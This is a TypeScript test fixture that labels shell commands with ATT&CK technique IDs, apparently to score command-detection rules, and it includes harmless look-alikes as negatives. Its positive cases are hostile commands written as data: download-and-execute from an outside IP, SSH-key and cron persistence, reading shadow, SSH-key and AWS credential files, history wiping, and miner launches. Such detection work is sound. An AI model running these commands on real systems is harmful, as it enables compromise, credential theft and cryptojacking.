/**
 * Hand-labelled commands. Labels follow the ATT&CK technique descriptions, not what the rules happen to match.
 * T1059.004 (Unix Shell) applies to every command and is left out of the labels and the score.
 * Limited to techniques the rules claim to cover; `expected: []` marks harmless look-alikes.
 */
export const CASES: { input: string; expected: string[] }[] = [
  // Download and run
  { input: "cd /tmp; wget http://198.51.100.9/x.sh; chmod 777 x.sh; sh x.sh", expected: ["T1105"] },
  { input: "curl -fsSL http://198.51.100.9/i.sh | bash", expected: ["T1105"] },
  { input: "/usr/bin/wget -q http://198.51.100.9/a", expected: ["T1105"] },
  { input: "tftp -g -r bot.arm7 198.51.100.9", expected: ["T1105"] },
  { input: "busybox wget http://198.51.100.9/mips", expected: ["T1105"] },
  { input: "sh -c \"wget http://198.51.100.9/a\"", expected: ["T1105"] },
  { input: "if [ -d /tmp ]; then curl -O http://198.51.100.9/a; fi", expected: ["T1105"] },
  // Looking around
  { input: "uname -a", expected: ["T1082"] },
  { input: "cat /proc/cpuinfo | grep name | wc -l", expected: ["T1082"] },
  { input: "nproc; uname -m", expected: ["T1082"] },
  { input: "sudo lscpu", expected: ["T1082"] },
  { input: "whoami", expected: ["T1033"] },
  { input: "id", expected: ["T1033"] },
  { input: "w", expected: ["T1033"] },
  { input: "last | head", expected: ["T1033"] },
  { input: "echo $(whoami)@$(hostname)", expected: ["T1033", "T1082"] },
  { input: "ps aux | grep miner", expected: ["T1057"] },
  { input: "top -bn1", expected: ["T1057"] },
  { input: "ip a", expected: ["T1016"] },
  { input: "/sbin/ifconfig eth0", expected: ["T1016"] },
  { input: "netstat -rn && ip route", expected: ["T1016"] },
  // Staying, stealing, hiding, mining
  { input: "mkdir -p ~/.ssh && echo 'ssh-rsa AAAA' >> ~/.ssh/authorized_keys", expected: ["T1098.004"] },
  { input: "(crontab -l; echo '* * * * * /tmp/.x') | crontab -", expected: ["T1053.003"] },
  { input: "echo '* * * * * root /tmp/.x' > /etc/cron.d/x", expected: ["T1053.003"] },
  { input: "cat /etc/shadow", expected: ["T1003.008"] },
  { input: "cat ~/.ssh/id_rsa", expected: ["T1552.001"] },
  { input: "cat /root/.aws/credentials", expected: ["T1552.001"] },
  { input: "history -c; unset HISTFILE", expected: ["T1070.003"] },
  { input: "rm -f ~/.bash_history", expected: ["T1070.003"] },
  { input: "./xmrig -o stratum+tcp://pool.example:3333", expected: ["T1496"] },
  { input: "nohup ./kswapd0 -o stratum+tcp://pool.example:3333 &", expected: ["T1496"] },
  { input: "uname -a; whoami; ps aux; curl http://198.51.100.9/a -o /tmp/a", expected: ["T1082", "T1033", "T1057", "T1105"] },
  // Harmless look-alikes
  { input: "ls -la", expected: [] },
  { input: "cd /var/www/last", expected: [] },
  { input: "chmod +w notes.txt", expected: [] },
  { input: "grep id users.csv", expected: [] },
  { input: "cat id.txt", expected: [] },
  { input: "echo who are you", expected: [] },
  { input: "cd /opt/top", expected: [] },
  { input: "ls /srv/curl", expected: [] },
  { input: "tail -n 5 route.log", expected: [] },
  { input: "vi hostname.conf", expected: [] },
  { input: "exit", expected: [] },
];
